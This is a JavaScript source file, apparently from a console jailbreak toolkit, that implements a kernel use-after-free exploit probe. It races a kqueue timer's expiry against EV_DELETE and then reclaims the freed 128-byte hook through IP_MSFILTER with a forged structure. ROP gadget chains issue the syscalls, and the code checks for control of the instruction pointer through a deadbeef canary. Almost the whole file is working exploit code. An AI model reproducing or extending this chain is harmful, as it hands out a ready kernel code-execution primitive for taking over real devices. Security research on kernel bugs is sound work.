// probe104 — kqueue EVFILT -15 expiry race + transient 128-byte reclaim.
//
// Static chain:
//   attach hrt timer -> at expiry, callout 0x8051f960 enqueues &hook->task
//   (hook+0x48) on the system taskqueue -> worker calls ta_func (hook+0x58)
//   with ta_context (hook+0x60).
//   EV_DELETE detaches and free(hook); sony_timer_cancel cannot stop a callout
//   that already fired, so the queued task now points at freed memory.
//
// Reclaim: IP_MSFILTER(numsrc=1) mallocs 128 bytes in the same malloc zone as
// the 0x68 hook and copyins our source array, but frees it before returning.
// The window is the syscall: if the worker dequeues during it, it reads our
// fake and calls ta_func = 0xffffffffdeadbeef -> distinctive kernel panic.
//
// Decoys: 16 extra hrt timers expire at the same 1 ms, building a taskqueue
// backlog. The victim is attached last so its task is queued near the tail.
//
// WARNING: this is the panic-prone UAF experiment. A panic whose RIP is
// 0xffffffffdeadbeef is controlled RIP; any other fault is the plain UAF.
const P104_IFINDEX = 1;
const P104_VICTIM = 0x4141;
const P104_DECOYS = 16;
const P104_CANARY = 0xffffffffdeadbeefn;
const P104_ARG = 0x4141414141414141n;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCK = b + 0x1bb10; // 97
  const KQUEUE = b + 0x1d2d0; // 362
  const KEVENT = b + 0x1b4b0; // 363
  const MOV_EDI = native_context.module + 0x25b5a51;

  const ts = malloc(16);
  write64(ts, 0);
  write64(ts + 8, 1000000); // 1 ms

  const tsTail = malloc(16);
  write64(tsTail, 0);
  write64(tsTail + 8, 5000000); // 5 ms

  // Fake 128-byte source array == future kss == fake hook.
  const fake = malloc(128);
  for (let i = 0; i < 128; i++) write8(fake + i, 0);
  write8(fake, 0x10); // valid source sockaddr: len
  write8(fake + 1, 2); // AF_INET
  write16(fake + 2, 0);
  write32(fake + 4, 0x0100007f); // 127.0.0.1
  write64(fake + 0x30, P104_CANARY); // callout fn
  write64(fake + 0x38, P104_ARG); // callout arg
  write64(fake + 0x48, 0); // task ta_link
  write64(fake + 0x50, 0); // task pending/flags
  write64(fake + 0x58, P104_CANARY); // task ta_func
  write64(fake + 0x60, P104_ARG); // task ta_context

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  const sockSlot = (() => {
    const slot = nextSlot();
    calls.push({ address: SOCK, args: [2, 2, 0], tag: 'sock4' });
    return slot;
  })();

  const rawSetsockopt = (optname, value, length, tag) => {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rax, 105,
        t.pop_rdi, sockSlot,
        MOV_EDI,
        t.pop_rsi, 0,
        t.pop_rdx, optname,
        t.pop_rcx, value,
        t.pop_r8, length,
        t.pop_r9, 0,
        t.syscall_wrapper,
        t.pop_rdi, self,
        t.store_rax,
      ],
      tag,
    });
  };

  // Three memberships for three transient reclaim windows.
  const groups = [0x010101e8, 0x020101e8, 0x030101e8]; // 232.1.1.1-3
  const msf = [];
  for (const group of groups) {
    const gr = malloc(0x88);
    for (let i = 0; i < 0x88; i++) write8(gr + i, 0);
    write32(gr, P104_IFINDEX);
    write8(gr + 8, 0x10);
    write8(gr + 9, 2);
    write16(gr + 10, 0);
    write32(gr + 12, group);
    rawSetsockopt(0x800050, gr, 0x88, 'join');

    const m = malloc(0x98);
    for (let i = 0; i < 0x98; i++) write8(m + i, 0);
    write32(m, P104_IFINDEX);
    write32(m + 4, 1); // INCLUDE
    write32(m + 8, 1); // nsrcs
    write8(m + 0x10, 0x10);
    write8(m + 0x11, 2);
    write16(m + 0x12, 0);
    write32(m + 0x14, group);
    write64(m + 0x90, fake);
    msf.push(m);
  }

  const kqSlot = (() => {
    const slot = nextSlot();
    calls.push({ address: KQUEUE, args: [], tag: 'kq' });
    return slot;
  })();

  // Build one changelist: 16 decoys then the victim.
  const entries = P104_DECOYS + 1;
  const ch = malloc(entries * 0x20);
  for (let i = 0; i < entries; i++) {
    const p = ch + i * 0x20;
    write64(p, i === entries - 1 ? P104_VICTIM : 0x5000 + i);
    write16(p + 8, -15);
    write16(p + 10, 0x11); // EV_ADD | EV_ONESHOT
    write32(p + 12, 0);
    write64(p + 16, ts);
    write64(p + 24, 0);
  }

  const rawKevent = (change, nchanges, tag) => {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rax, 363,
        t.pop_rdi, kqSlot,
        MOV_EDI,
        t.pop_rsi, change,
        t.pop_rdx, nchanges,
        t.pop_rcx, 0,
        t.pop_r8, 0,
        t.pop_r9, 0,
        KEVENT,
        t.pop_rdi, self,
        t.store_rax,
      ],
      tag,
    });
  };

  rawKevent(ch, entries, 'arm');
  calls.push({ rax: 240, address: t.syscall_wrapper, args: [ts, 0, 0, 0, 0, 0], tag: 'sleep1ms' });

  // Detach the victim: its callout already fired, so the task is queued.
  const del = malloc(0x20);
  write64(del, P104_VICTIM);
  write16(del + 8, -15);
  write16(del + 10, 0x2); // EV_DELETE
  write32(del + 12, 0);
  write64(del + 16, 0);
  write64(del + 24, 0);
  rawKevent(del, 1, 'del');

  // Transient reclaims: each allocates the 128-byte kss and copies `fake`.
  for (let i = 0; i < msf.length; i++) rawSetsockopt(0x80004a, msf[i], 0x98, 'msf' + (i + 1));

  calls.push({ rax: 240, address: t.syscall_wrapper, args: [tsTail, 0, 0, 0, 0, 0], tag: 'sleep5ms' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [];
  return calls;
}
